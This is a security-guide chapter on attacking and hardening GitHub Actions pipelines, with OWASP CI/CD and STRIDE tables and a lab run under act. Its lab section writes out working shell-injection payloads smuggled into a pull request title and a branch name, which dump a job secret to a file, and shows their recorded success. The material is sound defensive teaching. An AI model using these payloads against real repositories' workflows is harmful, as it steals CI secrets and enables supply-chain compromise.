# The pipeline as a target

> The pipeline holds the OIDC session, the registry push, the signing identity
> and the GitOps token. Anyone who can make it run their code can reach all
> four. This chapter maps the OWASP CI/CD Top 10 and a STRIDE pass onto the
> controls the guide already has. It then attacks a pipeline under act and
> fixes it: a template injection that writes a secret to a file, a
> `pull_request_target` run that hands a fork's Makefile the secret, and an
> artifact that poisons the privileged half of the safe split. It ends with a
> pinned, versioned template, a credential inventory, and two runs on GitHub
> itself: token limits and Harden-Runner in block mode.

**Estimated time:** ~40 min read · ~15 min hands-on (the lab job ran 23 s; the
quoted runner-side run took about four minutes)

**Tier:** A, with `cluster=none`. The lab builds no cluster and creates no
namespace. The transcript header still reads "a kind cluster of 0 nodes". Read
that as a leftover from the Tier A header: this run built no cluster. Run the
lab only on a machine you own. Its payloads write one file in a temporary
directory, and nothing else.

**Prerequisites:**

- [Part 07 ch.03][r01]: the pipeline stages,
  step 8 (`sign`) and step 10 (`workflow-hardening`)
- [Part 07 ch.04][r02]: the pull model, where the cluster pulls and CI never
  reaches in
- [Part 05 ch.09][r03]: keeping the controls true after the first install
- [Part 15 ch.02][r04]: the two pipeline failures it names, and the publish
  environment
- [Part 18 ch.01][r05]: the STRIDE method used below

**You'll know after this:**

- say who can start a pipeline run, and whose workflow file and code it uses
- say what a run can reach, and which of those things it can change
- explain why an expression in a `run:` step that reads a PR title is shell
  injection, and fix it by passing the value through `env:`
- show a `pull_request_target` workflow handing fork code the secrets, and
  build the `pull_request` plus `workflow_run` split that stops it
- treat an artifact from an unprivileged run as untrusted data
- map the ten CICD-SEC risks to the controls this guide has, and name the gap
  in each
- walk five STRIDE categories across four flows, name the cells left open,
  and point each row at a lab step or a source
- release a reusable workflow as a version, call it pinned by commit SHA, and
  say what a caller may not switch off
- read what a job's `GITHUB_TOKEN` can do under each `permissions` block, and
  what Harden-Runner in block mode refuses

<!-- tags: security, devsecops, ci-cd, github-actions, owasp-cicd-top-10, poisoned-pipeline-execution, pull-request-target, zizmor, harden-runner, reusable-workflows, credentials -->

## Why this exists

A pipeline is the one place where code becomes a release. It reads source,
builds an image, signs it, pushes it to a registry and tells the cluster what
to run. To do that it holds credentials for each step: an OIDC session that
exchanges a short-lived token for cloud access, a registry push, a signing
identity, and a GitOps token that lets it propose changes to the desired
state. Take the pipeline and you can ship whatever you like under the
project's name.

Part 07 ch.03 gives the pipeline one row in its threat table, and the row
says plainly that the pipeline is the attack. It lists the controls that
answer it: SHA-pinned actions, per-job `permissions`, zizmor and actionlint
failing the build. Part 15 ch.02 names a failure it calls the "CI ate my repo"
footgun. An untrusted pull request runs a workflow that can read secrets, and
one `echo` into a file, then a `curl` out, is enough to leak all of them.

This chapter takes the pipeline as the target. It asks who can start a run,
what the run can reach, and what it can change. Then it runs the attacks
from the lab against the guide's own workflow shapes, and maps the result to
the OWASP CI/CD risks and to a STRIDE pass over four flows. The controls it
names are ones the guide already has, some run and some only read. Where a
control is only partly in place, the gap is written next to it.

## Mental model

A workflow is a program whose inputs come from strangers. Three questions
describe any run of it: who started it and whose code is in it, what that
code can reach, and what it can change. Answer all three before you add a
control, because each control covers only one of them.

### Who starts it, and whose code runs

- A `push` to `main` runs the workflow file as it is on the pushed commit.
  Whoever can push to `main` can change what runs.
- A `pull_request` from a fork runs with a read-only `GITHUB_TOKEN` and
  without repository secrets, except the token itself
  ([GitHub docs][events]).
- On a `pull_request` run the workflow file is the merge commit's copy
  ([Part 15 ch.02][r04]), so a PR can edit the `if:` guard on its own run.
  Guards that depend on the file do not hold up against a PR that edits it.
- A `pull_request_target` run takes its workflow file from the base branch,
  and gets a read-write `GITHUB_TOKEN` even when the pull request comes from a
  fork. The risk is any later step that runs the pull request's code.
- A `workflow_run` run starts after another run finishes. It can read secrets
  and a write token even when the run that triggered it could not.

### What the run can reach

The publish job in Part 15 ch.02's example holds the OIDC session and the
GitOps token while it runs. The environment the job names supplies those
secrets, and the OIDC `sub` claim contains the environment's name, so the
cloud side can tell which job asked. The `GITHUB_TOKEN` scope
comes from the `permissions:` block at workflow and job level. Anything a
job can read, a step in that job can send somewhere else.

### What it can change

- The image in the registry, and its signature. A pushed digest is what the
  cluster pulls.
- The GitOps repository, by opening a pull request that the in-cluster
  controller then applies ([Part 07 ch.04][r02]).
- The artifacts the next job reads. A pull request can change an artifact that
  a privileged job later trusts ([GitHub Security Lab][pwn-requests]).
- What a later step executes. A pull request title or branch name that reaches
  a `run:` step becomes part of its script (Part 1 of the lab).

Each flow in the STRIDE pass below crosses one of these three questions.

## Threats and controls

Two tables follow. The first takes the OWASP CI/CD Top 10 risks one at a time.
The second runs STRIDE across four flows: developer to Git, Git to CI, CI to
the registry, and the registry to GitOps to the cluster. Each row of the
STRIDE table is either run in this lab, by step number, or cited to the
source in the last column.

The controls come from two places. [07.03][r01] runs its controls on this
repository's own pipeline. [15.02][r04] describes a workflow design for a
cloud account and says plainly that it does not run it, so a control taken
from 15.02 is read, not run. Each row says which.

### The ten OWASP CI/CD risks

The risk names and definitions come from the
[OWASP Top 10 CI/CD Security Risks][owasp-cicd]
project page, which labels itself a lab project and gives no version or
publication date. Each risk links to its own page.

| Risk | Definition | Control in the guide | Gap |
|---|---|---|---|
| [CICD-SEC-1](https://owasp.github.io/www-project-top-10-ci-cd-security-risks/CICD-SEC-01-Insufficient-Flow-Control-Mechanisms) Insufficient Flow Control Mechanisms | An attacker with permissions on one system in the CI/CD process can push malicious code or artifacts down the pipeline because no mechanism requires a further approval or review. | Deletion and non-fast-forward pushes are blocked on `main` ([07.03](../07-delivery/03-cicd-pipeline.md)). The publish environment allows deployments from `main` only and requires a reviewer ([15.02](../15-day-to-day-production-ops/02-application-cicd-pipelines.md)). | Nothing on `main` requires a review or a check. The ruleset has only the two rules above ([07.03](../07-delivery/03-cicd-pipeline.md#what-is-still-unproven)). |
| [CICD-SEC-2](https://owasp.github.io/www-project-top-10-ci-cd-security-risks/CICD-SEC-02-Inadequate-Identity-And-Access-Management) Inadequate Identity and Access Management | The difficulty of managing the many human and programmatic identities across CI/CD systems. | Per-job `permissions`. The workflows carry four `id-token: write` grants, and the lab checks that the OIDC job leaves no stored key behind (steps 21 and 23). | This chapter maps the grants in one repository. It does not inventory people or service accounts across other CI/CD systems. |
| [CICD-SEC-3](https://owasp.github.io/www-project-top-10-ci-cd-security-risks/CICD-SEC-03-Dependency-Chain-Abuse) Dependency Chain Abuse | An attacker's ability to abuse how workstations and build environments fetch code dependencies. | Actions are pinned to a full commit SHA ([07.03](../07-delivery/03-cicd-pipeline.md)). zizmor flags a reusable-workflow call pinned to `@main` or `@v1` (step 15). | The workflow lockfile does not cover reusable-workflow calls, so those pins are made by hand. Dependency attacks and update automation are taught in [18.05](05-dependency-attacks-and-update-automation.md). |
| [CICD-SEC-4](https://owasp.github.io/www-project-top-10-ci-cd-security-risks/CICD-SEC-04-Poisoned-Pipeline-Execution) Poisoned Pipeline Execution | Direct, indirect and public PPE: the attacker changes the CI configuration file, changes a file that the configuration references, or outside contributors' pull requests run unreviewed code in a public repository. | The guide's workflows use no `pull_request_target`, `workflow_run` or `issue_comment` (step 20). The lab runs the exploit (step 9) and then the split that stops it (steps 10 to 13). | The checkout v7 guard covers fork pull request refs only. It does not cover `git fetch`, `gh pr checkout` or downloaded artifacts. zizmor's `dangerous-triggers` audit flags the trigger (steps 2 and 8), so a later edit that adds it can be caught. |
| [CICD-SEC-5](https://owasp.github.io/www-project-top-10-ci-cd-security-risks/CICD-SEC-05-Insufficient-PBAC) Insufficient PBAC | Pipeline execution nodes reach many resources, so malicious code in a pipeline can move laterally. | Secrets are scoped to the publish environment and its two jobs (read in [15.02](../15-day-to-day-production-ops/02-application-cicd-pipelines.md)). The lab's legacy job with stored cloud keys (step 22) is replaced by an OIDC job (step 23). | Node sharing, node reset and network segmentation are not tested here. Harden-Runner has only run in audit mode in the guide's pipeline ([07.03](../07-delivery/03-cicd-pipeline.md)). Runner governance is taught in [18.09](09-runners-and-repository-governance.md). |
| [CICD-SEC-6](https://owasp.github.io/www-project-top-10-ci-cd-security-risks/CICD-SEC-06-Insufficient-Credential-Hygiene) Insufficient Credential Hygiene | An attacker's ability to obtain and use secrets and tokens spread through the pipeline. | Keyless signing gives a certificate that lives minutes, not a key to steal. The registry push uses the run's own token, not a stored password. Gitleaks and TruffleHog read every commit ([07.03](../07-delivery/03-cicd-pipeline.md)). Runner-side step 1 got HTTP 403 for a ref write under `permissions: {}`. | The GitOps token is a PAT or a GitHub App token held by the publish environment ([15.02](../15-day-to-day-production-ops/02-application-cicd-pipelines.md)), and a PAT is a stored credential. The lab's inventory reads workflow text only (step 21). GitHub says automatic redaction is not guaranteed. Secret practice, including leak response, is taught in [18.10](10-secrets-practice-and-leak-response.md). |
| [CICD-SEC-7](https://owasp.github.io/www-project-top-10-ci-cd-security-risks/CICD-SEC-07-Insecure-System-Configuration) Insecure System Configuration | Flaws in the settings and hardening of CI/CD systems. | zizmor and actionlint fail the build ([07.03](../07-delivery/03-cicd-pipeline.md), step 10). Harden-Runner is the first step of every job. Scorecard is a job that reports. | Harden-Runner runs in audit mode, and Scorecard stops nothing. Block mode is not on in the guide's pipeline. A separate workflow ran it (runner-side steps 6 and 7). |
| [CICD-SEC-8](https://owasp.github.io/www-project-top-10-ci-cd-security-risks/CICD-SEC-08-Ungoverned-Usage-of-3rd-Party-Services) Ungoverned Usage of 3rd Party Services | Third parties are given access to CI/CD resources too easily. | Third-party actions are pinned by SHA. The runner-side section shows an endpoint allow list in block mode, and a call that the list blocks (runner-side steps 6 and 7). | Nothing here vets a third-party action before it is pinned, and nothing reviews the pins on a schedule. |
| [CICD-SEC-9](https://owasp.github.io/www-project-top-10-ci-cd-security-risks/CICD-SEC-09-Improper-Artifact-Integrity-Validation) Improper Artifact Integrity Validation | An attacker pushes harmless-looking malicious code or artifacts because validation is insufficient. | The image is pushed once, after every other job passed. Its digest is signed keyless, with an SBOM and SLSA provenance ([07.03](../07-delivery/03-cicd-pipeline.md) step 8, [15.03](../15-day-to-day-production-ops/03-image-signing-and-provenance.md)). The lab's privileged job accepts one integer from an artifact and rejects anything else (steps 11 and 12); a naive reader leaks the secret (step 13). | No admission check verifies the signature. The Bookstore cluster does not run `verifyImages` ([07.03](../07-delivery/03-cicd-pipeline.md), and [05.07](../05-security/07-admission-control-and-policy-as-code.md) for the rule). The failed-gate path is read, not run ([07.03](../07-delivery/03-cicd-pipeline.md)). |
| [CICD-SEC-10](https://owasp.github.io/www-project-top-10-ci-cd-security-risks/CICD-SEC-10-Insufficient-Logging-And-Visibility) Insufficient Logging and Visibility | Insufficient logging and visibility lets an adversary hide through the kill chain. | Harden-Runner in audit mode records each job's outbound calls ([07.03](../07-delivery/03-cicd-pipeline.md), step 10). | The guide has no audit-log export, no alerting on it and no catalogue of its CI systems. This chapter does not add them. |

Read the table as a list of what is in place, not as a score. Two places sit
at the edge of the guide's controls: the cluster, which does not check
signatures at admission, and the runner, where egress is audited but not
blocked in the guide's own pipeline. The gap column names both.

### STRIDE across four flows

The method is [18.01][r05], and it is not re-taught here. The six categories
are the ones the [Microsoft Threat Modeling Tool][stride] uses. Every row ends
in a run (the lab step) or a citation.

Six of the 24 cells have no row, and they are left open rather than filled
with an unsourced claim. Denial of service has no row in any of the four
flows, because this chapter neither runs nor cites a control for runner-minute
or queue abuse. Repudiation has no row for Git to CI or for Registry to GitOps
to cluster.

| Flow | Category | Threat | Control | Evidence |
|---|---|---|---|---|
| Developer to Git | Spoofing | A commit or pull request claims an author it does not have | Signed commits and identity rules, taught in [18.09](09-runners-and-repository-governance.md) | Cited: OWASP CICD-SEC-9 recommends signed commits |
| Developer to Git | Tampering | A PR title or branch name becomes shell | Read the value through `env:`, never inline in `${{ }}` | Run, steps 4 to 6 |
| Developer to Git | Repudiation | History on `main` is rewritten or deleted | Ruleset blocks deletion and non-fast-forward pushes | Cited: [07.03](../07-delivery/03-cicd-pipeline.md) |
| Developer to Git | Information Disclosure | A secret is printed into a log | Keep secrets out of logs; redaction is not guaranteed ([GitHub docs](https://docs.github.com/en/actions/reference/security/secure-use)) | Cited: GitHub secure use |
| Developer to Git | Elevation of Privilege | A PR edits the workflow to widen its own run | The publish environment allows `main` only and requires a reviewer; the `if:` guard does not count | Cited: [15.02](../15-day-to-day-production-ops/02-application-cicd-pipelines.md) |
| Git to CI | Spoofing | A `workflow_run` job trusts a run that a fork started | Validate the artifact, and read only the fields the job needs | Run, steps 11 to 13 |
| Git to CI | Tampering | A fork PR changes the Makefile that a privileged job runs | The privileged job never runs PR code | Run, steps 7 and 9 |
| Git to CI | Information Disclosure | A PR-triggered run reaches a secret | No `pull_request_target`; the unprivileged build has no secret and the privileged step reads one integer | Run, steps 9 to 11 |
| Git to CI | Elevation of Privilege | `pull_request_target` hands a write token to fork code | Do not use the trigger; checkout v7 refuses fork refs in it | Run, step 9; cited: [checkout change](https://blog.github.com/changelog/2026-06-18-safer-pull_request_target-defaults-for-github-actions-checkout/) |
| CI to registry | Spoofing | A branch that should not publish pushes an image | Publish environment allows `main` only; the OIDC `sub` names the environment | Cited: [15.02](../15-day-to-day-production-ops/02-application-cicd-pipelines.md). Step 23 runs the OIDC job form |
| CI to registry | Tampering | A failed build is pushed and signed | `sign` waits for every other job | Cited: [07.03](../07-delivery/03-cicd-pipeline.md) step 8, read not run |
| CI to registry | Repudiation | No record of which run pushed a digest | The OIDC identity names the environment; the signature names the digest | Cited: [15.02](../15-day-to-day-production-ops/02-application-cicd-pipelines.md), [07.03](../07-delivery/03-cicd-pipeline.md) step 8 |
| CI to registry | Information Disclosure | A stored registry password leaks | The push uses the run's own token, not a stored PAT | Cited: [07.03](../07-delivery/03-cicd-pipeline.md), threat table |
| CI to registry | Elevation of Privilege | A stored cloud key outlives the job that used it | OIDC in place of the stored key, with a check that none is left | Run, steps 22 and 23 |
| Registry to GitOps to cluster | Spoofing | An unsigned image runs in the cluster | `verifyImages` at admission; not enforced in the Bookstore cluster | Cited: [05.07](../05-security/07-admission-control-and-policy-as-code.md); gap in [07.03](../07-delivery/03-cicd-pipeline.md) |
| Registry to GitOps to cluster | Tampering | A GitOps change points at a different digest | CI proposes a PR; the in-cluster controller applies it | Cited: [07.04](../07-delivery/04-gitops-argocd.md) |
| Registry to GitOps to cluster | Information Disclosure | The GitOps token leaks | The token is scoped to the publish environment | Cited: [15.02](../15-day-to-day-production-ops/02-application-cicd-pipelines.md); a PAT is long-lived |
| Registry to GitOps to cluster | Elevation of Privilege | CI holds a cluster credential | Push to Git and let the cluster pull | Cited: [07.03](../07-delivery/03-cicd-pipeline.md), [07.04](../07-delivery/04-gitops-argocd.md) |

### What changed in 2026

Three GitHub changes in 2026 bear on the answers above. A public repository
and a private one are treated differently, and this chapter did not query
this repository's own policy state, so check yours.

- **`pull_request_target` is blocked by default.** For public repositories
  with no applicable Actions event policy, the trigger is blocked from
  2026-12-02, which is already past. Private and internal repositories are not
  affected. You can allow it with an event policy, optionally for specific
  workflow files
  ([changelog][cl-prt],
  [docs][securely-prt]).
- **`actions/checkout` v7 refuses fork pull request code** in
  `pull_request_target` and `workflow_run` workflows. The opt-out input is
  `allow-unsafe-pr-checkout`. The backport to other majors was enforced from
  2026-07-20, v1 is unchanged, and a workflow pinned to a SHA, minor or patch
  version is not affected by the backport
  ([changelog][cl-checkout]).
  The guide pins `actions/checkout` v7.0.1, commit
  `3d3c42e5aac5ba805825da76410c181273ba90b1`.
- **Workflow execution protections are generally available** from 2026-09-17.
  They cover actor rules, event rules, workflow file targeting, insights, the
  REST API and an evaluate mode
  ([changelog][cl-protect]).

**Where the exploits ran.** The exploits in this chapter ran under
[act](https://nektosact.com/) v0.2.99, in the lab job on a GitHub Actions
runner. act ran them locally inside that job, and it did not send them to
GitHub's pipeline. With `-P ubuntu-latest=-self-hosted`, act runs the steps on
the host rather than in a container. Only the runner-side workflows exercised
GitHub itself, with the token scope test and the Harden-Runner egress block.
Those test scope and egress, not the exploits. Treat a passing exploit under
act as evidence about the shape of the workflow file, not as proof of what
GitHub does with a live fork PR.

## Diagrams

A pipeline is a target when a pull request can reach a job that holds a
secret. GitHub starts a workflow from one of three trigger shapes, and each
gives the job a different token and different secrets. The diagram shows the
three paths. Part 1 of the lab covers a risk that sits on any of them, an
expression written into a `run:` step. Part 2 covers the paths themselves.

```mermaid
flowchart TD
    PR["Fork pull request opened"] --> PRQ["pull_request"]
    PR --> PRT["pull_request_target"]
    PRQ --> TOK1["Read-only token, no secrets"]
    TOK1 --> ART["Builds and tests, saves an artifact"]
    PRT --> TOK2["Default-branch workflow file, write token, secrets"]
    TOK2 --> PWN["Checks out and runs fork code: pwn request"]
    ART --> WR["workflow_run on the default branch"]
    WR --> TOK3["Token and secrets, reads the artifact"]
    TOK3 --> UNT["Artifact is untrusted: validate, never run"]
```

On `pull_request`, a fork's workflow gets a read-only token and no secrets, so
its build has nothing to leak and saves what it made as an artifact. On
`pull_request_target`, the workflow file comes from the default branch, but
the token is writable and secrets are present. A step that checks out or runs
the fork's code hands that code the secrets. A `workflow_run` workflow is
privileged too, and the artifact it reads came from the untrusted run.

The lab builds this tree in one temporary directory, `<tmp>`, and removes it
at the end. Parts 1 and 2 run under act, in host mode, and Parts 3 and 4 read
the tree with the linters and plain shell. Part 5 is not in the tree: it runs
on GitHub, in a separate workflow.

```text
<tmp>/
├── bin/                  act, zizmor and actionlint, extracted (step 1)
├── arena/                a git repository holding the planted workflows
│   ├── event-*.json      the pull request events the steps replay
│   └── .github/workflows/
│       ├── triage.yml, triage-fixed.yml        Part 1
│       ├── pr-build.yml                        Part 2, pull_request_target
│       └── ci.yml, report.yml, report-naive.yml   Part 2, the split
├── fork/                 a base commit and a pull request commit (step 7)
├── artifact/, artifact-poisoned/   the file the unprivileged run saves
├── pwn/                  where every payload writes, and where the lab looks
├── templates/            the template repository, tags v1, v1.0.0, v2.0.0
├── consumer/, bumped/    the callers of Part 3
├── inventory.sh          the credential inventory of Part 4
└── legacy/, fixed/       a deploy workflow before and after OIDC
```

## Hands-on: the pipeline as a target

**Run it with its script.** The blocks below show what
[labs/18-08.sh](../examples/security-lab/labs/18-08.sh) runs, so do not paste
them as they stand.
From the root of the repository:
`bash full-guide/examples/security-lab/labs/18-08.sh`.

The lab is a script, [`labs/18-08.sh`][lab], run from a checkout of this
repository. It starts no cluster and creates no namespace. It runs `act`, a
local runner for GitHub Actions, and two linters against workflows it plants.
Every command and output block below is copied from the recorded run. The only
edits were removing terminal colour codes and turning tabs into spaces, and a
line that reads `# ...` marks a line left out.

The workflow files the lab plants are workflow files, not Kubernetes manifests,
so the manifest gates do not read them and the Pod baseline does not apply to
them. Each vulnerable one is named as vulnerable where it first appears, and
only the commands that exploit it carry the label "deliberate". Nothing here
runs against a cluster.

Where a result comes from matters. Parts 1 to 4 ran inside the lab script on
the runner. Only Parts 1 and 2 used act, and Parts 3 and 4 used the linters and
plain shell over files. act is not GitHub. Only Part 5 ran on GitHub.

### Lab header

- **Tier.** A. No cluster and no namespace.
- **Runner.** Ubuntu 26.04.1 LTS, 4 vCPU, about 16 GiB of memory, Docker 29.4.2.
- **Tools.** act v0.2.99, zizmor 1.31.1 and actionlint 1.7.12. Step 1 downloads
  each one and checks its SHA-256 before use, printing one `OK` line per asset.
- **Recorded run.** [Run 3][run3], which passed. The runner-side run whose
  output is appended to the transcript is [this one][runner-run].
- **Files.** The script is [`labs/18-08.sh`][lab]. The workflow that runs it on
  a GitHub runner is [`lab-on-runner.yml`][runner-wf]. The workflow for Part 5
  is [`lab-18-08-runner-side.yml`][runner-side-wf]. The full transcript is
  [`evidence/18-08.txt`][evidence].
- **Cleanup.** The lab removes its temporary directory. In Part 5, the
  token-write job deletes the ref it creates.

The act and actionlint digests come from each release's `checksums.txt`. The
zizmor digest is the asset digest GitHub shows for its release.

```text
244abf6b011257ae959be907d618a8243863991020190c9107e151b545e32cdd  act_Linux_x86_64.tar.gz
d185f726bdaf92df78273217dfdd24ebcd6b0ef48cf3ce776ff5762b6e138c99  zizmor-x86_64-unknown-linux-gnu.tar.gz
8aca8db96f1b94770f1b0d72b6dddcb1ebb8123cb3712530b08cc387b349a3d8  actionlint_1.7.12_linux_amd64.tar.gz
```

Four things went wrong on the way to the recorded run. The lab handles each
one now.

- **Run 1 failed at the transcript step.** It passed 15 checks, then the
  evidence leak check read `pipeline.yml@v1.0.0` as an email address. The
  caller by tag now uses `@v1`.
- **zizmor coloured its output on the runner.** A grep for `^error` found
  nothing. The lab passes `--color never`.
- **The first runner-side run failed at step 7.** The lab runs under
  `bash -e`, which stopped the step on curl's exit code.
- **act asked for a default image.** Without a `-P` platform mapping, act asks
  for one interactively ([act usage][act-usage]), so every act call in the lab
  carries `-P`.

### Part 0: the tools

Step 1 downloads the three tools, checks each digest, and unpacks them into
`bin/`. The lab script sets the variables, such as `ACT_ASSET` and `ACT_SHA`, and
defines `verify` as a shell function in `labs/18-08.sh`, so the command below
does nothing outside the script.
The tools are pinned by version and digest because they run on your machine.

```bash
curl -fsSL -o "$ACT_ASSET" "https://github.com/nektos/act/releases/download/$ACT/$ACT_ASSET" && verify "$ACT_ASSET" "$ACT_SHA"
```

<!-- gate: output -->

```text
act_Linux_x86_64.tar.gz: OK
```

```bash
curl -fsSL -o "$ZZ_ASSET" "https://github.com/zizmorcore/zizmor/releases/download/v$ZIZMOR/$ZZ_ASSET" && verify "$ZZ_ASSET" "$ZZ_SHA"
```

<!-- gate: output -->

```text
zizmor-x86_64-unknown-linux-gnu.tar.gz: OK
```

```bash
curl -fsSL -o "$AL_ASSET" "https://github.com/rhysd/actionlint/releases/download/v$ACTIONLINT/$AL_ASSET" && verify "$AL_ASSET" "$AL_SHA"
```

<!-- gate: output -->

```text
actionlint_1.7.12_linux_amd64.tar.gz: OK
```

```bash
tar -xzf "$ACT_ASSET" -C bin act && tar -xzf "$ZZ_ASSET" -C bin zizmor && tar -xzf "$AL_ASSET" -C bin actionlint
```

Each `OK` line means the file matched its published SHA-256. Then the lab asks
each tool for its version.

```bash
act --version; zizmor --version; actionlint -version | head -1
```

<!-- gate: output -->

```text
act version 0.2.99
zizmor 1.31.1
1.7.12
```

**What act is and is not.** act runs a workflow on your machine, or in a
container, from an event payload you supply. It is useful for seeing how a
workflow reads its inputs, but it is not GitHub. Its own
[unsupported features list][act-unsupported] says it ignores `job.permissions`
and `job.environment`, has an incomplete `github` context, and ignores
`concurrency`. A workflow that passes under act has not been shown to get the
permissions it asks for.

The [act usage guide][act-usage] documents the flags. `-e` takes an event file,
`-s NAME=value` sets a secret, `-W` selects one workflow, and
`-P platform=image` maps a runner label to an image.
`-P ubuntu-latest=-self-hosted` maps the label to the host, so each step runs
on the lab's own machine with no container. An exploit in that mode can do
whatever the lab's user can do. So each payload here is one file write,
to a directory the lab names.

### Part 1: template injection, then the env: fix

Part 1 uses one planted workflow, `triage.yml`, which is vulnerable on
purpose. It runs on `pull_request`, its job reads a secret into `env:`, and two
of its steps paste event values straight into `run:` lines.

The lab first scans the guide's own [vulnerable fixture][fixture].
[Chapter 07.03](../07-delivery/03-cicd-pipeline.md), step 10, runs zizmor on
that same file and expects `template-injection`. It shows the file by path and
labels its exploit commands **Deliberate**. This section does the same: the
workflow is a lab file, and the commands that exploit it carry the label.

**Step 2: the fixture, then the lab's own workflow, through both linters.**

```bash
zizmor --offline --no-progress --color never --format plain "$REPO/full-guide/examples/bookstore/ci/fixtures/vulnerable/bad-workflow.yml" 2>&1 | grep -E '^(error|warning|info)\[|findings|No findings'
```

<!-- gate: output -->

```text
warning[artipacked]: credential persistence through GitHub Actions artifacts
error[dangerous-triggers]: use of fundamentally insecure workflow trigger
error[template-injection]: code injection via template expansion
error[unpinned-uses]: unpinned action reference
7 findings (3 suppressed, 2 unsafe fixes): 0 informational, 0 low, 1 medium, 3 high
```

The summary counts 3 suppressed findings. zizmor's default persona hides some
findings from its output. The [zizmor usage guide][zizmor-usage] describes the
personas, and the auditor persona shows the hidden ones. The lab keeps the
default, so this output is what the default shows.

```bash
cat .github/workflows/triage.yml
```

<!-- gate: output -->

```text
name: triage
on:
  pull_request:
    types: [opened]
permissions: {}
jobs:
  triage:
    runs-on: ubuntu-latest
    permissions:
      contents: read
    env:
      DEPLOY_TOKEN: ${{ secrets.DEPLOY_TOKEN }}
    steps:
      - name: Greet the author
        run: echo "Triaging ${{ github.event.pull_request.title }}"
      - name: Name the branch
        run: echo "Branch ${{ github.head_ref }}"
```

The workflow-level `permissions` is `{}` and the job asks only for
`contents: read`. That does not stop this attack. The job still has
`DEPLOY_TOKEN`, and the title and branch name are values an outside contributor
chooses.

Actionlint is the second linter. The lab turns off its shellcheck and pyflakes
checks, and the grep keeps its `.github` lines.

```bash
actionlint -shellcheck= -pyflakes= .github/workflows/triage.yml 2>&1 | grep -E '^\.github'
```

<!-- gate: output -->

```text
.github/workflows/triage.yml:15:33: "github.event.pull_request.title" is potentially untrusted. avoid using it directly in inline scripts. instead, pass it through an environment variable. see https://docs.github.com/en/actions/reference/security/secure-use#good-practices-for-mitigating-script-injection-attacks for more details [expression]
.github/workflows/triage.yml:17:31: "github.head_ref" is potentially untrusted. avoid using it directly in inline scripts. instead, pass it through an environment variable. see https://docs.github.com/en/actions/reference/security/secure-use#good-practices-for-mitigating-script-injection-attacks for more details [expression]
```

Actionlint flags both expressions and names the fix: pass each value through an
environment variable.

```bash
zizmor --offline --no-progress --color never --format plain .github/workflows/triage.yml 2>&1 | grep -E '^(error|warning|info)\[|findings|No findings'
```

<!-- gate: output -->

```text
error[template-injection]: code injection via template expansion
error[template-injection]: code injection via template expansion
5 findings (3 suppressed, 2 unsafe fixes): 0 informational, 0 low, 0 medium, 2 high
```

zizmor reports the same two places as high-severity `template-injection`
errors. The [script injection guide][script-inj] explains the mechanism. A
`run` command is written to a temporary shell script on the runner, and the
`${{ }}` expressions are substituted before that script runs. A title with a
quote and a semicolon therefore becomes shell syntax. The guide lists `title`
and `head_ref` among the values an attacker can set.

**Step 3: an honest title and branch.** The control runs first. The event's
title is `Fix typo in README` and its branch is `docs/readme`.

```bash
act pull_request -W .github/workflows/triage.yml -e event-honest.json -s DEPLOY_TOKEN=lab-fake-deploy-token -P ubuntu-latest=-self-hosted --no-cache-server 2>&1 | grep -v -E '^(time=|level=)|^$'
```

<!-- gate: output -->

```text
[triage/triage] ⭐ Run Set up job
[triage/triage]   ✅  Success - Set up job
[triage/triage] ⭐ Run Main Greet the author
[triage/triage]   | Triaging Fix typo in README
[triage/triage]   ✅  Success - Main Greet the author [3.502673ms]
[triage/triage] ⭐ Run Main Name the branch
[triage/triage]   | Branch docs/readme
[triage/triage]   ✅  Success - Main Name the branch [2.695893ms]
[triage/triage] ⭐ Run Complete job
[triage/triage] Cleaning up container for job triage
[triage/triage]   ✅  Success - Complete job
[triage/triage] 🏁  Job succeeded
```

The secret is `-s DEPLOY_TOKEN=lab-fake-deploy-token`, a fake value, so the
lab shows where a real token goes without using one.

**Step 4: a title that carries a command (deliberate: the exploit).** The title
closes the quote the workflow opened, then runs a command that writes the job's
secret to a file.

```bash
jq -r .pull_request.title event-title.json
```

<!-- gate: output -->

```text
fix typo"; printenv DEPLOY_TOKEN > "$PWN/title.txt"; echo "
```

```bash
act pull_request -W .github/workflows/triage.yml -e event-title.json -s DEPLOY_TOKEN=lab-fake-deploy-token -P ubuntu-latest=-self-hosted --no-cache-server 2>&1 | grep -v -E '^(time=|level=)|^$'
```

<!-- gate: output -->

```text
[triage/triage] ⭐ Run Set up job
[triage/triage]   ✅  Success - Set up job
[triage/triage] ⭐ Run Main Greet the author
[triage/triage]   | Triaging fix typo
[triage/triage]   | 
[triage/triage]   ✅  Success - Main Greet the author [6.549877ms]
[triage/triage] ⭐ Run Main Name the branch
[triage/triage]   | Branch docs/readme
[triage/triage]   ✅  Success - Main Name the branch [2.706853ms]
[triage/triage] ⭐ Run Complete job
[triage/triage] Cleaning up container for job triage
[triage/triage]   ✅  Success - Complete job
[triage/triage] 🏁  Job succeeded
```

The job succeeds, and the log does not show the secret, because `printenv`
wrote to a file. The lab reads the file.

```bash
cat "$PWN/title.txt"
```

<!-- gate: output -->

```text
lab-fake-deploy-token

CHECK ok: the title injection wrote the job secret to a file
```

A clean log is not the test. GitHub's [secure use guide][secure-use] says
automatic redaction is not guaranteed. It matches the exact value of a secret
and nothing more, so a clean log does not show that a secret stayed secret.

**Step 5: a branch name that carries a command (deliberate: the exploit).** A
git branch name can hold characters a shell reads. The lab asks git first.

```bash
git check-ref-format --branch "$(jq -r .pull_request.head.ref event-branch.json)"
```

<!-- gate: output -->

```text
x";printenv${IFS}DEPLOY_TOKEN>"$PWN/branch.txt";echo${IFS}"y
```

Git accepts it. The name holds a quote, a `printenv` call, a redirect into
`$PWN`, and `${IFS}` where a space would be. The shell's `IFS` variable splits
words on spaces, so `${IFS}` expands to a separator and the name needs no
literal space.

```bash
act pull_request -W .github/workflows/triage.yml -e event-branch.json -s DEPLOY_TOKEN=lab-fake-deploy-token -P ubuntu-latest=-self-hosted --no-cache-server 2>&1 | grep -v -E '^(time=|level=)|^$'
```

<!-- gate: output -->

```text
[triage/triage] ⭐ Run Set up job
[triage/triage]   ✅  Success - Set up job
[triage/triage] ⭐ Run Main Greet the author
[triage/triage]   | Triaging Fix typo in README
[triage/triage]   ✅  Success - Main Greet the author [3.057825ms]
[triage/triage] ⭐ Run Main Name the branch
[triage/triage]   | Branch x
[triage/triage]   | y
[triage/triage]   ✅  Success - Main Name the branch [5.488489ms]
[triage/triage] ⭐ Run Complete job
[triage/triage] Cleaning up container for job triage
[triage/triage]   ✅  Success - Complete job
[triage/triage] 🏁  Job succeeded
```

The log shows `Branch x`, then `y` on its own line. The quote closed the
`echo` argument and the rest ran as shell.

```bash
